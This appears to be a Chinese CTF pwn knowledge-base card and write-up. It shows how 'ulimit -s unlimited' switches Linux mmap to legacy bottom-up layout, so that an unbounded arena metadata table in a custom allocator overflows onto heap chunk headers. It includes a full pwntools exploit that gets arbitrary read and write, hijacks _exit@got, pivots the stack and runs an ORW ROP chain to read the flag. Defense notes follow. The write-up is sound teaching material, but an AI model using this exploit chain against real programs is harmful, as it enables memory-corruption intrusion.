---
id: ctf-pwn-ulimit-stack-unlimited-legacy-mmap-layout-arena-overflow
title: ulimit -s unlimited 触发 legacy 自底向上 mmap 布局：把自定义 mmap 堆的 arena 元数据越界从 guard 页改落到堆上，覆写 chunk 头获得任意地址读写
type: scenario
domain: ctf
path: ctf/pwn
technique: ulimit-stack-unlimited-legacy-mmap-layout-arena-overflow-heap
tags:
- ctf
- pwn
- mmap
- heap
- linux
- ulimit
- mmap-layout
- custom-allocator
- arbitrary-rw
- rop
- orw
- seccomp
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1453
  verified_at: '2026-12-21T04:23:33+08:00'
  notes: 已对照原文全文（文章无图片）逐段核对：init 三次 mmap（PROT_NONE guard 0x1000、RW arena 0x1000、RW heap 0x3000，flags 0x22）、arena 结构（heap 起始/top/size 0x3000/count 及 (ptr,size|1) 表项）、alloc/edit/show/delete 伪代码、0x10 对齐与 heap 上界检查、mmap_is_legacy 源码（旧版含 RLIMIT_STACK 判断、新版删除）与 ulimit -s unlimited 切换 legacy 自底向上布局、exp 全流程（0x100 次 alloc(0x20) 填满 0x3000 heap、表项 254/255 写到 heap+0/+0x10、show(255) 泄 heap+0x2fd0、edit(255) 尾字节 0x20+换行把相邻 size 抬成 0x0a20、environ 泄栈、write_addr 两次 edit 造伪 chunk、_exit@got 劫持 pop-pop-pop-ret + pop rbp/leave;ret 栈迁移、heap+0xd0 的 ORW 链）均与原文一致；卡内已匿名化（二进制名写作 chall，无赛事/题名/出题方/flag 值）。原文的 libc 2.23 与 4.4.0-114 内核属解题环境，未填 affected_versions 正确。未本地复跑 exp。
url: /docs/ctf/pwn/ctf-pwn-ulimit-stack-unlimited-legacy-mmap-layout-arena-overflow/
draft: false
kb_aliases:
- ulimit -s unlimited 改变 mmap 布局
- legacy mmap 布局 切换
- mmap 自底向上 布局
- RLIMIT_STACK 无限 mmap 布局
- mmap_is_legacy
- 自定义 mmap 堆 arena 元数据越界
- arena 表项溢出覆盖堆块头
---

## 一句话结论

x86_64 默认 mmap 自顶向下分配，程序按「guard(PROT_NONE) → arena 元数据 → heap」顺序映射时内存从高到低是 guard | arena | heap，arena 表项数组无上限增长只会撞上 PROT_NONE guard 页；以 `ulimit -s unlimited`（RLIMIT_STACK=RLIM_INFINITY）启动后内核 `mmap_is_legacy()` 返回 1，mmap 改为自底向上，内存从低到高变为 guard | arena | heap，arena 紧贴 heap 下方，多分配的 arena 表项恰好溢出到 heap 开头、覆盖最早 chunk 的头（next/size 被写成 allocator 的「块地址, 长度|1」表项），size 从 0x20 被抬到 0x31 后多出 0x10 字节可篡改下一块头，从而造伪 chunk 得到任意地址读/写，再泄 libc/栈、劫持 `_exit@got` 经 `leave;ret` 栈迁移到堆上 ORW ROP 链读 flag。

## 原理

- **自研 mmap「堆」的结构**：init 依次做三次匿名映射（flags 均为 MAP_PRIVATE|MAP_ANONYMOUS）：① `mmap(0, 0x1000, PROT_NONE)`，丢弃返回值的 guard 页；② `manager = mmap(0, 0x1000, RW)`，即 arena：`+0x00` heap 起始、`+0x08` top 指针、`+0x10` heap 大小（0x3000）、`+0x18` chunk 计数、`+0x20` 起是 (pointer, size|1) 表项数组；③ `mmap(0, 0x3000, RW)` 作为 heap。alloc(size) 按 0x10 对齐切块（块 = 0x10 头 [next, user_size] + 用户区，新块头插到链表 `current`），每次新分配把 `(chunk_addr, aligned_size|1)` 追加到 `manager+0x20+16*count` 并 `count++`——**count 没有任何上限校验**；heap 侧唯一的边界检查是 `heap_start + 0x3000 < top + size`，它只约束 heap 自身不越出映射，不保护 arena。
- **默认布局为什么"看起来"完备**：不改 rlimit 时，x86_64 的 mmap 是 top-down（后映射的地址更低），三次映射后从低到高是 heap(0x3000) | manager(0x1000) | guard(0x1000 PROT_NONE)。arena 表项数组向高地址增长，254 个表项（0xFE0 字节）就填满 manager，第 255 个越界写入正好落在上方的 PROT_NONE guard 页 → 段错误，看似"边界检查做得好"。同时 heap 的 top 紧邻 manager 下沿，heap 侧的 `top+size` 检查也确实挡得住 heap 向 manager 方向越界。
- **布局反转（关键）**：内核 `mmap_is_legacy()`（arch/x86/mm/mmap.c）在 `current->personality & ADDR_COMPAT_LAYOUT`、`rlimit(RLIMIT_STACK) == RLIM_INFINITY`、`sysctl_legacy_va_layout` 任一成立时返回 1，改走 legacy 自底向上布局（先来的映射在低地址）。`ulimit -s unlimited` 命中第二条：三次映射从低到高变为 guard | manager | heap，manager 紧贴 heap 下方（manager+0x1000 == heap），arena 元数据数组向上越界就落进 heap。原文在 4.4.0 内核实测有效，作者自述其 4.13 内核上该判断不再生效（声称被移除）未复现成功；复现前应先用 gdb / `/proc/pid/maps` 确认 `ulimit -s unlimited` 之后映射顺序确实变成自底向上（行为随内核/发行版而异）。
- **arena 表项溢出落到 heap**：0x20 用户块的块步长是 0x30（0x10 头 + 0x20 用户区），`0x100` 个块恰好填满 0x3000 的 heap（0x100*0x30 = 0x3000，边界检查用严格 `<` 恰好放行）。此时 arena 表项 254、255 越出 manager（写 manager+0x1000、manager+0x1010），在 legacy 布局下正好写入 heap+0x00 和 heap+0x10：最早分配的 chunk（链表第 255 跳，位于 heap+0）的 `next`、`size` 和头两个数据 qword 被替换成 `(chunk254 地址, 0x31)` 与 `(chunk255 地址, 0x31)`。
- **泄露 heap**：最早 chunk 的数据区首 qword 变成了 chunk255 的地址 = heap + 255*0x30 = heap+0x2fd0；`show(255)` 走 255 跳到它，直接 printf 出这个指针，得到 heap 基址（程序无 PIE，但 heap 本身是 mmap 随机地址，必须先泄）。
- **写宽放大**：该 chunk 的 size 字段被 arena 表项写成 0x31（aligned_size|1），`edit(255)` 的 `fgets(buf, size, stdin)` 上限从 0x20 变成 0x31（可写 0x30 字节），比本块槽位多 0x10 字节，正好覆盖到内存上相邻的下一块头（next、size）。
- **伪 chunk → 任意地址读**：把某块的 next 改成 `target-0x10`、size 改成大值（如 0x200），链表遍历（show/edit 都是 `v2 = current; 走 index 次 v2 = *v2`）在第 index 跳就落到 `target-0x10` 这个"假 chunk"：`show` 打印 `(target-0x10)+0x10 = target` 处的 `%s` → 任意地址读；`edit` 对它调用 `fgets(target, size)` → 任意地址写。原文 exp 的 `write_addr(index, target, data)` 就是：第一次 `edit(index, 0x20 填充 + p64(target) + p64(0x200))` 借 0x30 字节载荷改出伪 chunk（next=target, size=0x200），第二次同 index 的 edit 走链已落到伪 chunk 上，把 data 写到 target+0x10。
- **换行补齐小技巧**：第一阶段 `edit(255, ... + p64(got-0x10) + '\x20')` 后，sendline 追加的 `'\n'`(0x0a) 与末尾 `'\x20'` 一起把相邻块的 size 写成 0x0a20，给后续 `edit(254, ...)` 一个大写入长度，才能写入 `environ-0x10` 和 0x200 这两个 qword。
- **收尾（seccomp 只放行 ORW）**：程序无 PIE、Partial RELRO、NX、无可执行段，并装了只允许 open/read/write 的 seccomp。exp 先泄 `__libc_start_main@got` 得 libc → 泄 libc `environ` 得栈 → `write_addr` 把 `_exit@got` 改成 `pop r13; pop r14; pop r15; ret`（相邻 GOT 槽写入占位值/puts/mmap 与 `flag\0`）→ 在栈上 `_exit` 调用返回地址附近布置 `pop rbp; ret` + heap 上 ROP 基址 + `leave; ret` → `pop rbp` 把 rbp 设为 heap 地址后 `leave;ret` 把栈迁移到 heap 上的 ORW 链 → 菜单选 exit 触发 `_exit` 即跑 ORW 链读 flag。

## 触发条件

- 目标为 Linux x86_64 程序，用多次顺序 `mmap` 自建内存管理器（元数据/控制区与数据区是相邻的独立映射），且其越界检查/元数据布局隐含依赖默认的 top-down mmap 顺序（如把 guard 页放在某个映射「上方」、或把"数据区上沿紧邻元数据区"当前提）。
- 元数据表（arena 表项、块计数等）只放不计次数/或没有针对自身映射大小的边界校验，越界后能写到相邻映射。
- 运行目标进程的 RLIMIT_STACK 可被设为 unlimited（本地利用模式下攻击者自己 `ulimit -s unlimited` / `ulimit -Ss unlimited` 再起程序）；目标内核的 `mmap_is_legacy()` 仍检查 `rlimit(RLIMIT_STACK) == RLIM_INFINITY`（原文 4.4.0-114 内核实测有效；作者报告 4.13 内核未生效，需实测确认）。
- 后续 ROP 阶段还依赖：无 PIE/Partial RELRO 便于 GOT 劫持、存在可用的 syscall gadget 与 seccomp 只允许 ORW（决定用 open/read/write 链而非 execve）。

## 利用步骤

1. 逆向确认：init 的三次 mmap 顺序（guard → arena → heap 各自大小与 flags）、arena 表项格式 `(ptr, size|1)` 与 `count` 无上限、heap 边界检查 `heap_start + heap_size < top + v4` 只护 heap；确认 edit/show 是沿 `current` 链表走 index 跳、edit 用块头 `size` 作 fgets 长度。
2. 以 `ulimit -s unlimited` 启动目标（或对服务端确认其 RLIMIT_STACK 为 unlimited）；用 gdb 看 `info proc mappings`/`/proc/pid/maps`，确认映射变为 guard | arena | heap 且 manager+0x1000 == heap。
3. `alloc(0x20)` × 0x100：恰好填满 0x3000 heap，arena 表项 254/255 溢出写入 heap+0/+0x10，覆写最早 chunk 的头与数据。
4. `show(255)` 泄 heap：内容首 qword = chunk255 地址 = heap+0x2fd0。
5. `edit(255, 0x20*'a' + p64(__libc_start_main@got-0x10) + '\x20')`：借 0x31 的 size 多写 0x10 字节，把下一块 next 改为 `got-0x10`、size 被末尾字节+换行抬成 0x0a20；再 `show(255)` 走链落到伪 chunk，printf 出 GOT 中的 libc 指针，得 libc 基址。
6. `edit(254, 0x20*'a' + p64(environ-0x10) + p64(0x200))` 后 `show(254)` 泄 libc `environ` 的栈值，`ret_addr = stackleak - 0x100`（按该二进制栈布局的固定 offset，换环境需重算）。
7. `write_addr(253, _exit@got-0x20, payload)`：写入占位 qword×2（`libc_base-0xe98`、`libc_base-0x210790`）+ `pop r13; pop r14; pop r15; ret` + puts + mmap + `'flag\0'`，使 `_exit@got` 指向 pop-pop-pop-ret。
8. `write_addr(252, ret_addr-0x20+8, 0 + 0 + pop_rbp_ret + ebp_base + leave_ret)`：在 `_exit` 调用栈槽处布置 `pop rbp; ret` → rbp=heap+0xd0-8 → `leave;ret` 迁移到 heap。
9. `edit(251, orw_payload)` 把 0x100 字节的 open/read/write ORW 链（尾部补 `'flag\0'`）写到 heap+0xd0；菜单选 exit 触发 `_exit@got` → pop-pop-pop-ret 跳过 3 个栈槽落到 `pop rbp; ret` → `leave;ret` → 执行 heap 上 ORW 链读出 flag。

## PoC

```python
# 原文 exp 精简（二进制/libc 文件名与偏移按原环境，本地先 ulimit -s unlimited）
#coding:utf-8
from pwn import *

binary = ELF('./chall')
libc   = ELF('./libc.so.6')
p = process('./chall', env={"LD_PRELOAD": './libc.so.6'})   # 或 remote(host, port)

def menu(op):   p.sendlineafter('>', str(op))
def alloc(size): menu(0); p.sendlineafter('size:', str(size))
def edit(index, data): menu(1); p.sendlineafter('index:', str(index)); p.sendlineafter('content:', data)
def show(index): menu(2); p.sendlineafter('index:', str(index))
def delete(index): menu(3); p.sendlineafter('index:', str(index))

for i in range(0x100):          # 0x100*0x30 填满 0x3000 heap；表项 254/255 溢出到 heap+0/+0x10
    alloc(0x20)

# heap leak：index 255 = 最早 chunk，其 data 首 qword 被表项 255 写成 chunk255 地址
show(255)
p.recvuntil('content: ')
heap_base = u64(p.recv(6).ljust(8, '\x00')) - 0x2fd0

# size 已是 0x31：多写 0x10 字节，改下一块 next=__libc_start_main@got-0x10；尾字节+'\n' 把 size 抬成 0x0a20
payload = b'a' * 0x20 + p64(binary.got['__libc_start_main'] - 0x10) + b'\x20'
edit(255, payload)
show(255)                       # 走 255 跳落到伪 chunk，打印 GOT 里的 libc 指针
p.recvuntil('content: ')
libc_base = u64(p.recv(6).ljust(8, '\x00')) - libc.symbols['__libc_start_main']

# 泄 environ 得栈
payload = b'a' * 0x20 + p64(libc_base + libc.symbols['environ'] - 0x10) + p64(0x200)
edit(254, payload)
show(254)
p.recvuntil('content: ')
stackleak = u64(p.recv(6).ljust(8, '\x00'))
ret_addr  = stackleak - 0x100

def write_addr(index, target, data):    # 先改出 next=target/size=0x200 的伪 chunk，再同 index 写入
    edit(index, b'a' * 0x20 + p64(target) + p64(0x200))
    edit(index, data)

ppp_ret   = 0x4012ce   # pop r13; pop r14; pop r15; ret
pop_rbp   = 0x4007d0   # pop rbp; ret
leave_ret = 0x400be2   # leave; ret
ebp_base  = heap_base + 0xd0 - 8

# _exit@got -> pop-pop-pop-ret
write_addr(253, binary.got['_exit'] - 0x20,
           p64(libc_base - 0xe98) + p64(libc_base - 0x210790) + p64(ppp_ret) +
           p64(libc_base + libc.symbols['puts']) + p64(libc_base + libc.symbols['mmap']) + b'flag\x00')
# 栈上布置 pop rbp -> ebp_base，再 leave;ret 迁到 heap
write_addr(252, ret_addr - 0x20 + 8,
           p64(0) * 2 + p64(pop_rbp) + p64(ebp_base) + p64(leave_ret))

# heap 上 ORW ROP 链（seccomp 只放行 open/read/write）
pop_rdi = libc_base + 0x21102
pop_rsi = libc_base + 0x202e8
pop_rdx = libc_base + 0x1b92
pop_rax = libc_base + 0x33544
syscall = libc_base + 0xbc375
orw  = p64(pop_rdi) + p64(ebp_base + 0x108) + p64(pop_rsi) + p64(0) + p64(pop_rdx) + p64(0) + p64(pop_rax) + p64(2) + p64(syscall)   # open("flag")
orw += p64(pop_rdi) + p64(3) + p64(pop_rsi) + p64(ebp_base + 0x200) + p64(pop_rdx) + p64(0x30) + p64(pop_rax) + p64(0) + p64(syscall)  # read
orw += p64(pop_rdi) + p64(1) + p64(pop_rsi) + p64(ebp_base + 0x200) + p64(pop_rdx) + p64(0x30) + p64(pop_rax) + p64(1) + p64(syscall)  # write
orw  = orw.ljust(0x100, b'z') + b'flag\x00'
edit(251, orw)

menu(9)                 # exit -> _exit@got(pop-pop-pop-ret) -> pop rbp -> leave;ret -> heap ORW 链
p.interactive()
```

## 变体与关联

- 触发 legacy 布局的三条途径都来自同一个 `mmap_is_legacy()`：`ulimit -s unlimited`（RLIMIT_STACK=RLIM_INFINITY）、`personality(ADDR_COMPAT_LAYOUT)`（如 `setarch -L` 一类）、`sysctl vm.legacy_va_layout=1`。任何能让目标进程的这三个条件之一成立的场合都可以替代 ulimit。
- 只要目标的自研分配器把「映射的相对位置」当安全前提（guard 页方向、元数据与数据区相邻方向、用 heap 起点+固定大小来算越界），同样的布局反转就能把原本撞 guard 的越界改道到数据区，或把按"top-down 下方就是 heap"推理的检查变成错判。
- 该题后半段是通用套路：无 PIE + Partial RELRO 下泄 GOT → 泄 environ → 劫持 `_exit@got` 到多 pop gadget → `leave;ret` 栈迁移到堆上 ROP；seccomp 只放行 ORW 时用 syscall gadget 拼 open/read/write。
- 同类「自研 mmap 堆」的其他攻击面（任意 free 进 fastbin 改 vtable 等）见 `ctf-pwn-mmap-heap-arbitrary-free-state-vtable-fastbin-onegadget`；自定义分配器溢出改写块头另见 `ctf-pwn-custom-allocator-strlen-overflow-unlink-top-chunk-relocate-stack-shellcode`。

## 检测与防御

- 自研分配器的安全性不能建立在 mmap 默认布局上：arena 表项数组必须按映射大小做 `count` 上限校验；块 size 等元数据若会被堆上数据覆盖，任何基于该 size 的读写都等于放权。
- 至少应在 arena 两侧都放 guard 页只是缓解——legacy 布局下 guard 的位置会随调用顺序变化，根本解法是显式边界检查（`count < max_entries`、`size <= 已分配长度`）。
- 服务化部署时由父进程固定 RLIMIT_STACK 并检查 personality/legacy_va_layout；本地利用场景中，可设 ulimit 的进程本身会改变自己的映射布局，审计时应把「进程可自改 rlimit/personality」视为可利用条件。
- 检测/复现提示：`ulimit -Ss unlimited` 后用 `/proc/<pid>/maps` 观察匿名映射地址是递增（legacy）还是递减（top-down）；不同内核 `mmap_is_legacy()` 行为可能不同（原文报告 4.4 有效、4.13 无效），需要以实测为准。
